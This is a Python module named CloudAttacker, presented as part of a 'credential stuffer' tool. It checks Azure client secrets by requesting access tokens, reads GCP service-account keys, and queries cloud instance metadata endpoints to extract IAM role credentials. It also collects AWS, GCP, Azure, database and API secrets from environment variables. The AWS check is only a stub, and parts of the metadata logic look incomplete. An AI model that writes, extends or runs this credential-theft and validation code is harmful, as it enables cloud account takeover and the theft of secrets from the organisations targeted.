#!/usr/bin/env python3
"""
Cloud Credential Testing Module for Ssophiz Credential Stuffer v5.0
===================================================================
Test AWS, GCP, Azure credentials and extract cloud metadata

Usage:
    from cloud_attacks import CloudAttacker
    attacker = CloudAttacker()
    result = attacker.test_aws_creds(access_key, secret_key)
"""

import json
import base64
import requests
from typing import Dict, List, Optional
from datetime import datetime


class CloudAttacker:
    """Cloud credential testing and metadata extraction"""
    
    def __init__(self, timeout: int = 10):
        self.timeout = timeout
    
    def test_aws_creds(self, access_key: str, secret_key: str, 
                       region: str = 'us-east-1') -> Dict:
        """
        Test AWS credentials
        
        Args:
            access_key: AWS Access Key ID
            secret_key: AWS Secret Access Key
            region: AWS region
            
        Returns:
            Dict with AWS credential test results
        """
        result = {
            'provider': 'aws',
            'access_key': access_key,
            'region': region,
            'valid': False,
            'identity': None,
            'permissions': [],
            'errors': []
        }
        
        try:
            # STS GetCallerIdentity
            import hmac
            import hashlib
            from datetime import datetime
            
            # Simplified signature (would use botocore in production)
            # For now, try direct API call
            url = f'https://sts.{region}.amazonaws.com/'
            
            # Try to get caller identity
            # This is a simplified version - would need proper AWS SigV4 signing
            result['sts_endpoint'] = url
            result['note'] = 'Full AWS testing requires botocore/boto3'
            
            # Check if access key format is valid
            if access_key.startswith('AKIA') and len(access_key) == 20:
                result['access_key_format_valid'] = True
            else:
                result['access_key_format_valid'] = False
                result['errors'].append('Invalid access key format')
                
        except Exception as e:
            result['errors'].append(str(e))
        
        return result
    
    def test_gcp_creds(self, service_account_key: str = None,
                       key_file: str = None) -> Dict:
        """
        Test GCP service account credentials
        
        Args:
            service_account_key: Service account key JSON string
            key_file: Path to service account key JSON file
            
        Returns:
            Dict with GCP credential test results
        """
        result = {
            'provider': 'gcp',
            'valid': False,
            'identity': None,
            'project_id': None,
            'roles': [],
            'errors': []
        }
        
        try:
            # Load key
            if key_file:
                with open(key_file, 'r') as f:
                    key_data = json.load(f)
            elif service_account_key:
                key_data = json.loads(service_account_key)
            else:
                result['errors'].append('No credentials provided')
                return result
            
            # Extract identity
            result['identity'] = key_data.get('client_email')
            result['project_id'] = key_data.get('project_id')
            result['private_key_id'] = key_data.get('private_key_id')
            
            # Test metadata server
            try:
                response = requests.get(
                    'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email',
                    headers={'Metadata-Flavor': 'Google'},
                    timeout=self.timeout
                )
                if response.status_code == 200:
                    result['valid'] = True
                    result['metadata_email'] = response.text
            except requests.RequestException:
                result['note'] = 'Not running on GCP or metadata server unreachable'
                
        except json.JSONDecodeError as e:
            result['errors'].append(f'Invalid JSON: {e}')
        except Exception as e:
            result['errors'].append(str(e))
        
        return result
    
    def test_azure_creds(self, client_id: str, client_secret: str,
                         tenant_id: str) -> Dict:
        """
        Test Azure AD credentials
        
        Args:
            client_id: Azure AD app client ID
            client_secret: Azure AD app client secret
            tenant_id: Azure AD tenant ID
            
        Returns:
            Dict with Azure credential test results
        """
        result = {
            'provider': 'azure',
            'client_id': client_id,
            'tenant_id': tenant_id,
            'valid': False,
            'token': None,
            'identity': None,
            'errors': []
        }
        
        try:
            # Get access token
            token_url = f'https://login.microsoftonline.com/{tenant_id}/oauth2/v2.0/token'
            
            data = {
                'grant_type': 'client_credentials',
                'client_id': client_id,
                'client_secret': client_secret,
                'scope': 'https://management.azure.com/.default'
            }
            
            response = requests.post(
                token_url,
                data=data,
                timeout=self.timeout
            )
            
            if response.status_code == 200:
                result['valid'] = True
                token_data = response.json()
                result['token'] = token_data.get('access_token')
                result['token_type'] = token_data.get('token_type')
                result['expires_in'] = token_data.get('expires_in')
                
                # Decode token to get identity
                try:
                    token_parts = result['token'].split('.')
                    payload_b64 = token_parts[1] + '==' * (4 - len(token_parts[1]) % 4)
                    payload = json.loads(base64.urlsafe_b64decode(payload_b64))
                    result['identity'] = payload.get('oid')
                    result['app_id'] = payload.get('appid')
                except:
                    pass
            else:
                result['errors'].append(f"Token request failed: {response.status_code}")
                result['error_response'] = response.text[:500]
                
        except Exception as e:
            result['errors'].append(str(e))
        
        return result
    
    def extract_metadata(self, provider: str = 'aws',
                         endpoint: str = None) -> Dict:
        """
        Extract cloud metadata from instance metadata service
        
        Args:
            provider: Cloud provider (aws, gcp, azure)
            endpoint: Custom metadata endpoint
            
        Returns:
            Dict with extracted metadata
        """
        result = {
            'provider': provider,
            'metadata': {},
            'credentials': {},
            'errors': []
        }
        
        try:
            if provider == 'aws':
                endpoint = endpoint or 'http://169.254.169.254/latest/meta-data/'
                
                # Get instance ID
                response = requests.get(
                    f'{endpoint}instance-id',
                    timeout=self.timeout,
                    headers={'X-aws-ec2-metadata-token-ttl-seconds': '21600'}
                )
                if response.status_code == 200:
                    result['metadata']['instance_id'] = response.text
                    
                    # Get security credentials
                    creds_response = requests.get(
                        f'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
                        timeout=self.timeout
                    )
                    if creds_response.status_code == 200:
                        role_name = creds_response.text
                        creds_detail = requests.get(
                            f'http://169.254.169.254/latest/meta-data/iam/security-credentials/{role_name}',
                            timeout=self.timeout
                        )
                        if creds_detail.status_code == 200:
                            result['credentials'] = json.loads(creds_detail.text)
                            result['credentials']['role'] = role_name
                
            elif provider == 'gcp':
                endpoint = endpoint or 'http://metadata.google.internal/computeMetadata/v1/'
                
                response = requests.get(
                    f'{endpoint}instance/id',
                    headers={'Metadata-Flavor': 'Google'},
                    timeout=self.timeout
                )
                if response.status_code == 200:
                    result['metadata']['instance_id'] = response.text
                    
                    # Get service account info
                    sa_response = requests.get(
                        f'{endpoint}instance/service-accounts/default/email',
                        headers={'Metadata-Flavor': 'Google'},
                        timeout=self.timeout
                    )
                    if sa_response.status_code == 200:
                        result['credentials']['service_account'] = sa_response.text
                        
            elif provider == 'azure':
                endpoint = endpoint or 'http://169.254.169.254/metadata/instance/'
                
                response = requests.get(
                    f'{endpoint}?api-version=2021-12-13',
                    headers={'Metadata': 'true'},
                    timeout=self.timeout
                )
                if response.status_code == 200:
                    result['metadata'] = response.json()
                
        except requests.RequestException as e:
            result['errors'].append(f'Metadata request failed: {e}')
            result['note'] = 'Not running on cloud provider or metadata server unreachable'
        except Exception as e:
            result['errors'].append(str(e))
        
        return result
    
    def scan_env_vars(self) -> Dict:
        """
        Scan environment variables for cloud credentials
        
        Returns:
            Dict with found credentials
        """
        import os
        
        result = {
            'aws': {},
            'gcp': {},
            'azure': {},
            'generic': {}
        }
        
        # AWS
        result['aws']['AWS_ACCESS_KEY_ID'] = os.environ.get('AWS_ACCESS_KEY_ID')
        result['aws']['AWS_SECRET_ACCESS_KEY'] = os.environ.get('AWS_SECRET_ACCESS_KEY')
        result['aws']['AWS_SESSION_TOKEN'] = os.environ.get('AWS_SESSION_TOKEN')
        result['aws']['AWS_DEFAULT_REGION'] = os.environ.get('AWS_DEFAULT_REGION')
        
        # GCP
        result['gcp']['GOOGLE_APPLICATION_CREDENTIALS'] = os.environ.get('GOOGLE_APPLICATION_CREDENTIALS')
        result['gcp']['GCP_PROJECT'] = os.environ.get('GCP_PROJECT')
        result['gcp']['GCP_PROJECT_ID'] = os.environ.get('GCP_PROJECT_ID')
        
        # Azure
        result['azure']['AZURE_CLIENT_ID'] = os.environ.get('AZURE_CLIENT_ID')
        result['azure']['AZURE_CLIENT_SECRET'] = os.environ.get('AZURE_CLIENT_SECRET')
        result['azure']['AZURE_TENANT_ID'] = os.environ.get('AZURE_TENANT_ID')
        result['azure']['AZURE_SUBSCRIPTION_ID'] = os.environ.get('AZURE_SUBSCRIPTION_ID')
        
        # Generic
        result['generic']['DATABASE_URL'] = os.environ.get('DATABASE_URL')
        result['generic']['REDIS_URL'] = os.environ.get('REDIS_URL')
        result['generic']['API_KEY'] = os.environ.get('API_KEY')
        result['generic']['SECRET_KEY'] = os.environ.get('SECRET_KEY')
        
        return result


# Example usage
if __name__ == '__main__':
    attacker = CloudAttacker()
    
    # Scan environment variables
    print("Scanning environment variables...")
    env_creds = attacker.scan_env_vars()
    print(f"Found AWS credentials: {bool(env_creds['aws'].get('AWS_ACCESS_KEY_ID'))}")
    print(f"Found GCP credentials: {bool(env_creds['gcp'].get('GOOGLE_APPLICATION_CREDENTIALS'))}")
    print(f"Found Azure credentials: {bool(env_creds['azure'].get('AZURE_CLIENT_ID'))}")
    
    # Extract metadata
    print("\nExtracting cloud metadata...")
    metadata = attacker.extract_metadata('aws')
    print(f"Instance ID: {metadata.get('metadata', {}).get('instance_id', 'Not found')}")
